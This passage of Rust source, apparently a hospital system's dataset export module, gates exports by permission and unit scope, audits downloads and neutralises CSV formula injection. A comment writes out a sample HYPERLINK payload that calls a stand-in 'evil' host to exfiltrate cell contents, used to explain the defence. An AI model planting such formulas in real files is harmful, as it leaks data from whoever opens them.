        | "service_catalog" | "placement_policy" | "compat_matrix" | "visit_hours" | "vehicles" => {
            "referentiel"
        }
        "users" | "audit_log" => "comptes",
        n if n.starts_with("pb_") => "plan_blanc",
        _ => "activite",
    }
}

/// The module a dataset belongs to, when the screen that shows it is gated by
/// a module grant rather than by the unit scope alone.
///
/// Without this, `pb_recalls` would be readable by anyone with an account,
/// while the screen that renders the same rows needs the plan blanc module.
/// The export may not be wider than the screen.
fn module_of(name: &str) -> Option<&'static str> {
    if name.starts_with("pb_") {
        Some("plan-blanc")
    } else {
        None
    }
}

/// Every dataset the registry knows about.
///
/// A list rather than a discovery mechanism, and paired with a test that
/// every name in it resolves through [`dataset`]. The alternative is a
/// `match` arm that exists but is unreachable from the picker (invisible
/// work), or a name in the picker with no arm behind it (a button that
/// 400s on click). Both are silent until someone needs them; the test is
/// not.
const DATASETS: &[&str] = &[
    // activity
    "patients",
    "beds",
    "stays",
    "blocks",
    "work_orders",
    "turnovers",
    "meal_orders",
    "transports",
    "bookings",
    "visits",
    "assets",
    "rentals",
    "maintenance_plans",
    // referentiels
    "specialties",
    "block_reasons",
    "room_types",
    "unit_profiles",
    "providers",
    "service_catalog",
    "placement_policy",
    "compat_matrix",
    "visit_hours",
    "vehicles",
    "menus",
    // comptes
    "users",
    "audit_log",
    // plan blanc
    "pb_activations",
    "pb_beds",
    "pb_expansions",
    "pb_targets",
    "pb_recalls",
    "pb_delegations",
    "pb_journal",
    "pb_triage",
    "pb_supervision",
    "pb_corrections",
];

#[derive(serde::Serialize)]
struct DatasetInfo {
    name: &'static str,
    /// Picker section: `referentiel`, `activite`, `comptes`, `plan_blanc`.
    group: &'static str,
    /// Whether the rows are narrowed to the units this caller can see.
    scoped: bool,
    admin: bool,
    importable: bool,
    /// How many rows this caller would get.
    ///
    /// `null` when the count could not be taken. Reported rather than shown
    /// as zero: an empty dataset and a broken one are different things to
    /// the person deciding what to hand over, and a zero that might be a
    /// failure is worse than no number.
    count: Option<i64>,
    /// Why the count failed, when it did. Also the only way a dataset whose
    /// SQL has gone stale becomes visible without someone clicking it.
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
}

/// `GET /api/export` — what this caller may export, with row counts.
///
/// The counts are not a convenience. Wrapping each dataset's query in
/// `count(*)` runs every query in this file on every load of the admin
/// tab, which is the cheapest available smoke test that a migration did
/// not orphan a column a dataset reads.
async fn registry(
    State(state): State<AppState>,
    user: AuthUser,
) -> ApiResult<axum::Json<Vec<DatasetInfo>>> {
    // Same gate as the export itself, and it has to be here too: this endpoint
    // names every dataset and reports how many rows each holds, which is a map
    // of the hospital's contents. Someone who may not take data out should not
    // get the inventory either.
    ApiError::ensure(
        user.may_export(),
        ApiError::Forbidden,
        "your account is not granted export; ask an administrator to enable it",
    )?;

    let visible = visible_units(&user);
    let mut out = Vec::with_capacity(DATASETS.len());

    for name in DATASETS {
        let ds = dataset(name)?;
        if ds.admin && !user.is_admin() {
            continue;
        }
        if let Some(module) = module_of(name) {
            if !user.has_module(module) {
                continue;
            }
        }
        let (count, error) = count_rows(&state.pool, name, &ds, visible.as_deref()).await;
        out.push(DatasetInfo {
            name,
            group: group_of(name),
            scoped: ds.scoped,
            admin: ds.admin,
            importable: crate::api::import::IMPORTABLE.contains(name),
            count,
            error,
        });
    }

    Ok(axum::Json(out))
}

/// The rows of a dataset for this caller, from whichever producer owns it.
///
/// One function rather than two call sites, so the count the registry shows
/// and the file the export writes cannot end up coming from different places.
async fn rows_for(
    name: &str,
    ds: &Dataset,
    pool: &PgPool,
    visible: Option<&[Uuid]>,
) -> ApiResult<Vec<Vec<String>>> {
    if ds.sql.is_empty() {
        // The one dataset whose bottom layer is a Rust function rather than
        // a query — see `settings::export_rows`.
        return match name {
            "placement_policy" => crate::api::settings::export_rows(pool).await,
            other => Err(ApiError::Internal(format!(
                "`{other}` has no SQL and no Rust producer"
            ))),
        };
    }
    if ds.scoped {
        collect(pool, ds.sql, visible).await
    } else {
        collect_unscoped(pool, ds.sql).await
    }
}

/// Rows a dataset would render for this scope, best-effort.
///
/// Bounded by a timeout because `audit_log` is the one table here that
/// grows without a bound, and a registry that hangs for ninety seconds on
/// a year-old deployment reads as a dead server rather than as a big
/// table. A timeout reports `null`, which the UI shows as unknown.
///
/// The `AssertSqlSafe` wrapper is not papering over a hole: the composed
/// string is a fixed template around `ds.sql`, which is a `&'static str`
/// written in this file, and the only runtime value — the unit scope — goes
/// through a bind parameter. Nothing a caller controls reaches the SQL text.
async fn count_rows(
    pool: &PgPool,
    name: &str,
    ds: &Dataset,
    scope: Option<&[Uuid]>,
) -> (Option<i64>, Option<String>) {
    if ds.sql.is_empty() {
        // A Rust-produced dataset is counted by generating it. These are
        // dozens of rows, so the cost is nil and the alternative — a count
        // that disagrees with the file — is not worth the saving.
        return match tokio::time::timeout(
            std::time::Duration::from_secs(5),
            rows_for(name, ds, pool, scope),
        )
        .await
        {
            Err(_) => (None, Some("timed out".into())),
            Ok(Err(e)) => {
                tracing::warn!(error = ?e, "export preview: row generation failed");
                (None, Some("could not count rows".into()))
            }
            Ok(Ok(rows)) => (Some(rows.len() as i64), None),
        };
    }

    let sql = format!("SELECT count(*) FROM ({}) AS pm_export_rows", ds.sql);
    let query = if ds.scoped {
        sqlx::query(sqlx::AssertSqlSafe(sql)).bind(scope.map(|v| v.to_vec()))
    } else {
        sqlx::query(sqlx::AssertSqlSafe(sql))
    };

    match tokio::time::timeout(std::time::Duration::from_secs(5), query.fetch_one(pool)).await {
        Err(_) => (
            None,
            Some("count timed out — the table is too large to count".into()),
        ),
        Ok(Err(e)) => {
            tracing::warn!(%e, "export preview: count failed");
            (None, Some("could not count rows".into()))
        }
        Ok(Ok(row)) => (row.try_get::<i64, _>(0).ok(), None),
    }
}

#[derive(serde::Deserialize)]
struct ExportQuery {
    /// Narrow to one unit on top of what the caller may already see.
    unit: Option<Uuid>,
    /// Narrow to a set of units, comma-separated.
    ///
    /// This exists because the scope control on the screens is not a unit
    /// picker. `ScopePicker` selects a building or a pôle as readily as a
    /// unit, and the screen resolves that client-side into a list of unit
    /// ids. A single `unit=` parameter cannot carry a building, so an
    /// export from a building-scoped screen would have had to either ignore
    /// the scope — handing over a wider file than the operator was looking
    /// at — or pretend the filter did not exist.
    units: Option<String>,
}

/// The unit list a `units=` parameter asked for.
///
/// Every id must parse. A silently skipped malformed id is a ward missing
/// from the file with nothing said about it, which is the one outcome this
/// parameter exists to prevent.
fn parse_units(raw: &str) -> ApiResult<Vec<Uuid>> {
    raw.split(',')
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| {
            Uuid::parse_str(s)
                .map_err(|_| ApiError::BadRequest(format!("`{s}` in `units` is not a unit id")))
        })
        .collect()
}

async fn export(
    State(state): State<AppState>,
    user: AuthUser,
    Path(name): Path<String>,
    Query(q): Query<ExportQuery>,
) -> ApiResult<(axum::http::HeaderMap, Vec<u8>)> {
    // The gate comes before anything else, including resolving the dataset name.
    // An account that may not export should get the same answer for a dataset
    // that exists as for one that does not — otherwise "403 on `patients`,
    // 400 on `patientz`" is a free enumeration of this file's registry for
    // someone who was never allowed in.
    ApiError::ensure(
        user.may_export(),
        ApiError::Forbidden,
        "your account is not granted export; ask an administrator to enable it",
    )?;

    let ds = dataset(&name)?;
    if ds.admin {
        user.require(Role::Admin)?;
    }
    // The plan blanc screens are behind a module grant; an export of the same
    // rows cannot be behind less. `visible_units` does not help here — these
    // datasets are deliberately not unit-scoped, because the crisis they
    // describe is hospital-wide.
    if let Some(module) = module_of(&name) {
        ApiError::ensure(
            user.has_module(module),
            ApiError::Forbidden,
            format!(
                "this export belongs to the « {module} » module, which your account is not \
                 granted"
            ),
        )?;
    }

    let mut visible = visible_units(&user);
    // The narrowing is an intersection, and asking for a unit the caller
    // cannot see is refused rather than dropped. Dropping it would produce a
    // file that looks like the one that was asked for and is not.
    let asked: Vec<Uuid> = match (&q.unit, &q.units) {
        (Some(one), _) => vec![*one],
        (None, Some(list)) => parse_units(list)?,
        (None, None) => Vec::new(),
    };
    if !asked.is_empty() {
        // Asking to narrow a dataset that has no unit column would otherwise
        // succeed and return the whole hospital — a file that looks like the
        // one that was asked for and is not. Refusing is the only honest
        // answer available.
        ApiError::ensure(
            ds.scoped,
            ApiError::BadRequest,
            format!("`{name}` is a hospital-wide dataset and cannot be narrowed to a unit"),
        )?;
        let outside: Vec<String> = asked
            .iter()
            .filter(|u| visible.as_ref().map(|v| !v.contains(u)).unwrap_or(false))
            .map(|u| u.to_string())
            .collect();
        ApiError::ensure(
            outside.is_empty(),
            ApiError::Forbidden,
            format!("these units are outside your scope: {}", outside.join(", ")),
        )?;
        visible = Some(asked);
    }

    let rows = rows_for(&name, &ds, &state.pool, visible.as_deref()).await?;

    let body = render(ds.headers, &rows);
    let mut h = axum::http::HeaderMap::new();
    h.insert(
        header::CONTENT_TYPE,
        HeaderValue::from_str("text/csv; charset=utf-8").unwrap(),
    );
    let now = Utc::now();
    h.insert(
        header::CONTENT_DISPOSITION,
        HeaderValue::from_str(&format!(
            "attachment; filename=\"{name}-{:04}{:02}{:02}-{:02}{:02}.csv\"",
            now.year(),
            now.month(),
            now.day(),
            now.hour(),
            now.minute()
        ))
        .unwrap(),
    );

    // Bulk egress gets an accountability trail: who pulled which dataset and
    // how many rows it held. The board may show patients to any authenticated
    // user by design; an untracked full CSV export does not have to be.
    crate::audit::record(
        &state.pool,
        Some(&user),
        "export.downloaded",
        "export",
        None,
        serde_json::json!({ "dataset": name, "rows": rows.len() }),
    )
    .await;

    Ok((h, body))
}

/// Runs a scoped query and returns every cell as text.
async fn collect(
    pool: &PgPool,
    sql: &'static str,
    scope: Option<&[Uuid]>,
) -> ApiResult<Vec<Vec<String>>> {
    let rows = sqlx::query(sql)
        .bind(scope.map(|v| v.to_vec()))
        .fetch_all(pool)
        .await?;
    Ok(text_cells(&rows))
}

/// The same without a scope parameter, for the registry datasets.
async fn collect_unscoped(pool: &PgPool, sql: &'static str) -> ApiResult<Vec<Vec<String>>> {
    let rows = sqlx::query(sql).fetch_all(pool).await?;
    Ok(text_cells(&rows))
}

fn text_cells(rows: &[sqlx::postgres::PgRow]) -> Vec<Vec<String>> {
    rows.iter()
        .map(|r| {
            (0..r.columns().len())
                // A column that is not text, or is NULL, becomes empty
                // rather than failing the whole export. Every query here is
                // written to avoid that; the fallback is so one unexpected
                // NULL cannot take a report down.
                .map(|i| r.try_get::<String, _>(i).unwrap_or_default())
                .collect()
        })
        .collect()
}

// ---------------------------------------------------------------------------
// CSV
// ---------------------------------------------------------------------------

/// One cell, escaped.
///
/// Beyond CSV quoting, a cell that begins with a formula trigger (`=`, `+`,
/// `-`, `@`, or a leading tab/CR) is prefixed with a single quote. Otherwise
/// Excel and Sheets evaluate it when the file is opened: patient notes, victim
/// corrections and free-text names are attacker-influenceable, so a cell of
/// `=HYPERLINK("http://evil/"&A1,"x")` would exfiltrate another cell to an
/// external host on the recipient's machine. The quote forces the cell to be
/// read as literal text; the guard fires even when the value is quoted for
/// commas, because Excel strips the surrounding quotes before evaluating.
fn cell(v: &str) -> String {
    let text = match v.chars().next() {
        Some(c) if matches!(c, '=' | '+' | '-' | '@' | '\t' | '\r') => format!("'{v}"),
        _ => v.to_string(),
    };
    if text.contains(',') || text.contains('"') || text.contains('\n') || text.contains('\r') {
        format!("\"{}\"", text.replace('"', "\"\""))
    } else {
        text
    }
}

/// Renders a document.
///
/// The UTF-8 BOM and the CRLF endings are not decoration and not a
/// Windows reflex. Excel on a ward PC picks the encoding from the BOM and
/// the line ending from CRLF; without them a French export arrives as
/// « HÃ´pital » with every row folded into one. The file is meant to be
/// double-clicked by someone who is not thinking about encodings.
fn render(headers: &[&str], rows: &[Vec<String>]) -> Vec<u8> {
    let mut out = String::from("\u{feff}");
    out.push_str(
        &headers
            .iter()
            .map(|h| cell(h))
            .collect::<Vec<_>>()
            .join(","),
    );
    out.push_str("\r\n");
    for r in rows {
        out.push_str(&r.iter().map(|c| cell(c)).collect::<Vec<_>>().join(","));
        out.push_str("\r\n");
    }
    out.into_bytes()
}

/// A small CSV reader.
///
/// Hand-rolled rather than pulled from a crate: the build runs against a
/// sealed registry with no network, and the whole thing is one field's
/// state machine — cheaper to write than to justify a dependency for.
/// Handles quoted fields, a doubled quote as an escape, commas and
/// newlines inside quotes, CRLF or LF, and a leading byte-order mark.
pub(crate) fn parse_csv(input: &str) -> Vec<Vec<String>> {
    let mut rows: Vec<Vec<String>> = Vec::new();
    let mut row: Vec<String> = Vec::new();
    let mut field = String::new();
    let mut quoted = false;
    let mut chars = input.chars().peekable();

    if chars.peek() == Some(&'\u{feff}') {
        chars.next();
    }

    while let Some(c) = chars.next() {
        if quoted {
            if c == '"' {
                if chars.peek() == Some(&'"') {
                    chars.next();
                    field.push('"');
                } else {
                    quoted = false;
                }
            } else {
                field.push(c);
            }
        } else if c == '"' && field.is_empty() {
            quoted = true;
        } else if c == ',' {
            row.push(std::mem::take(&mut field));
        } else if c == '\n' {
            row.push(std::mem::take(&mut field));
            rows.push(std::mem::take(&mut row));
        } else if c == '\r' {
            // A bare CR ends the line; a CRLF is ended by the LF next turn.
            if chars.peek() != Some(&'\n') {
                row.push(std::mem::take(&mut field));
                rows.push(std::mem::take(&mut row));
            }
        } else {
            field.push(c);
        }
    }

    if !field.is_empty() || !row.is_empty() {
        row.push(std::mem::take(&mut field));
        rows.push(std::mem::take(&mut row));
    }

    rows.into_iter()
        .filter(|r| !(r.len() == 1 && r[0].trim().is_empty()))
        .collect()
}

/// Header row → per-row lookup that does not care about column order.
///
/// A spreadsheet reorders columns; someone saves `Nom` before `Prénom`
/// because that is how they thought about it. Matching on the header name
/// rather than the position is the difference between an import that
/// works from any file and one that quietly writes first names into
/// surnames.
pub(crate) struct Record {
    headers: Vec<String>,
    values: Vec<String>,
    /// One-based line number for error messages, counting the header row.
    pub line: usize,
}

impl Record {
    pub fn get(&self, name: &str) -> Option<&str> {
        let idx = self
            .headers
            .iter()
            .position(|h| h.trim().eq_ignore_ascii_case(name))?;
        self.values.get(idx).map(|s| s.as_str())
    }

    pub fn need(&self, name: &str, errors: &mut Vec<String>) -> String {
        match self.get(name) {
            Some(v) if !v.trim().is_empty() => v.trim().to_string(),
            _ => {
                errors.push(format!("`{name}` is required"));
                String::new()
            }
        }
    }

    pub fn opt(&self, name: &str) -> Option<String> {
        self.get(name)
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
    }

    pub fn int(&self, name: &str, errors: &mut Vec<String>) -> Option<i64> {
        match self.opt(name) {
            Some(s) => match s.parse::<i64>() {
                Ok(n) => Some(n),
                Err(_) => {
                    errors.push(format!("`{name}` must be a whole number, got `{s}`"));
                    None
                }
            },
            None => None,
        }
    }
}

/// Turns parsed rows into records keyed by the file's own header row.
pub(crate) fn records(rows: Vec<Vec<String>>) -> ApiResult<Vec<Record>> {
    if rows.len() < 2 {
        return Err(ApiError::BadRequest(
            "the file has a header but no rows".into(),
        ));
    }
    let headers = rows[0]
        .iter()
        .map(|h| h.trim().to_string())
        .collect::<Vec<_>>();
    Ok(rows[1..]
        .iter()
        .enumerate()
        .map(|(i, v)| Record {
            headers: headers.clone(),
            values: v.clone(),
            // +2: the header occupies line 1, and this slice starts at 0.
            line: i + 2,
        })
        .collect())
}

/// Codes are lowercased on the way in, the way the seeded ones are, so a
/// file typed in caps does not create a second `WATER` beside `water`.
pub(crate) fn norm_code(raw: &str) -> String {
    raw.trim().to_lowercase()
}

pub(crate) fn is_valid_code(code: &str) -> bool {
    !code.is_empty()
        && code
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every name the registry advertises must resolve to a real query.
    ///
    /// Without this, a typo in `DATASETS` is a button in the admin tab that
    /// 400s on click, and nothing short of a human pressing it finds out.
    #[test]
    fn every_listed_dataset_resolves() {
        for name in DATASETS {
            assert!(
                dataset(name).is_ok(),
                "`{name}` is listed in DATASETS but dataset() does not know it"
            );
        }
    }

    #[test]
    fn dataset_list_has_no_duplicates() {
        let mut seen = std::collections::HashSet::new();
        for name in DATASETS {
            assert!(seen.insert(name), "`{name}` appears twice in DATASETS");
        }
    }

    /// An importable dataset that is not exportable is a dead end: the admin
    /// has no way to see what is already there before pushing a file into it.
    #[test]
    fn every_importable_dataset_is_also_exportable() {
        for name in crate::api::import::IMPORTABLE {
            assert!(
                DATASETS.contains(name),
                "`{name}` can be imported but not exported"
            );
        }
    }

    #[test]
    fn every_dataset_has_a_known_group() {
        const KNOWN: &[&str] = &["referentiel", "activite", "comptes", "plan_blanc"];
        for name in DATASETS {
            assert!(
                KNOWN.contains(&group_of(name)),
                "`{name}` maps to the unknown group `{}`",
                group_of(name)
            );
        }
    }

    /// The plan blanc datasets are not unit-scoped, so the module grant is
    /// the only thing standing between an account and the recall list. If a
    /// `pb_` dataset ever stopped mapping to a module, that would be a hole
    /// this test closes rather than a note someone has to remember.
    #[test]
    fn plan_blanc_datasets_are_module_gated() {
        for name in DATASETS {
            if name.starts_with("pb_") {
                assert_eq!(
                    module_of(name),
                    Some("plan-blanc"),
                    "`{name}` looks like a plan blanc dataset but is not gated"
                );
                assert!(
                    !dataset(name).unwrap().scoped,
                    "`{name}` is hospital-wide by design; scoping it would hide rows the \
                     crisis screen shows"
                );
            } else {
                assert_eq!(module_of(name), None, "`{name}` is not a module dataset");
            }
        }
    }

    /// The users export is the file that gets emailed. It must not carry
    /// the columns that would turn a leak into a breach.
    #[test]
    fn users_export_omits_credentials() {
        let ds = dataset("users").unwrap();
        assert!(ds.admin, "the user list must stay admin-only");
        for forbidden in ["password", "hash", "failed", "locked", "token"] {
            for h in ds.headers {
                assert!(
                    !h.to_lowercase().contains(forbidden),
                    "`{h}` should not appear in the users export"
                );
            }
        }
    }

    /// CSV formula injection. A cell that Excel or Sheets would evaluate as a
    /// formula is prefixed with a quote so it is read as text. The payload a
    /// patient note or a victim correction could carry is exactly this shape,
    /// and it executes on the machine that opens the file, not the server.
    #[test]
    fn formula_cells_are_neutralised() {
        for trigger in ["=1+1", "+1", "-1", "@SUM(A1)", "\t=x", "\r=x"] {
            let out = cell(trigger);
            // Strip the surrounding CSV quotes a wrapped field carries; what
            // Excel evaluates is the inner text, which must lead with `'`.
            let inner = out.strip_prefix('"').unwrap_or(&out);
            assert!(
                inner.starts_with('\''),
                "`{trigger}` must be neutralised, got `{out}`"
            );
        }
        // Ordinary text, numbers and negative-number-like text that is not a
        // leading operator are left exactly alone — no false neutralising.
        assert_eq!(cell("Dupont"), "Dupont");
        assert_eq!(cell("42"), "42");
        assert_eq!(cell("2026-01-31"), "2026-01-31");
        // A leading operator that also needs CSV quoting is guarded first, then
        // quoted: the quote survives Excel stripping the outer CSV quotes.
        assert_eq!(cell("=1,2"), "\"'=1,2\"");
    }

    /// headers, or the rendered CSV shifts one column left from the header
    /// row and every consumer reads surnames out of the first-name column.
    #[test]
    fn header_count_matches_selected_columns() {
        for name in DATASETS {
            let ds = dataset(name).unwrap();
            // The Rust-produced datasets have no SQL to parse; their shape is
            // fixed by the code that builds the rows.
            if ds.sql.is_empty() {
                continue;
            }
            let list = select_list(ds.sql);

            let mut depth = 0i32;
            let mut cols = 1usize;
            for c in list.chars() {
                match c {
                    '(' => depth += 1,
                    ')' => depth -= 1,
                    ',' if depth == 0 => cols += 1,
                    _ => {}
                }
            }
            assert_eq!(
                cols,
                ds.headers.len(),
                "`{name}` declares {} headers but selects {} columns\n  list: {list}",
                ds.headers.len(),
                cols
            );
        }
    }

    /// The SELECT list of a dataset query: everything between the leading
    /// `SELECT` and the *top-level* `FROM`.
    ///
    /// Top-level is the whole point. Several datasets carry a correlated
    /// `(SELECT count(*) FROM bed_blocks ...)` inside their column list, and
    /// a naive search for `" FROM "` stops inside that subquery — which is
    /// how this test first reported six declared headers as one column.
    fn select_list(sql: &str) -> &str {
        let upper = sql.to_uppercase();
        let bytes = upper.as_bytes();
        let mut depth = 0i32;
        let mut from = None;

        for i in 0..bytes.len() {
            match bytes[i] {
                b'(' => depth += 1,
                b')' => depth -= 1,
                b'F' if depth == 0 => {
                    if !upper[i..].starts_with("FROM") {
                        continue;
                    }
                    let before_ok = i == 0 || !bytes[i - 1].is_ascii_alphabetic();
                    let after = i + 4;
                    let after_ok = after >= bytes.len() || !bytes[after].is_ascii_alphabetic();
                    if before_ok && after_ok {
                        from = Some(i);
                        break;
                    }
                }
                _ => {}
            }
        }

        let from = from.expect("dataset SQL has no top-level FROM");
        let start = sql[..from]
            .find("SELECT")
            .expect("dataset SQL has no SELECT")
            + "SELECT".len();
        sql[start..from].trim()
    }
}
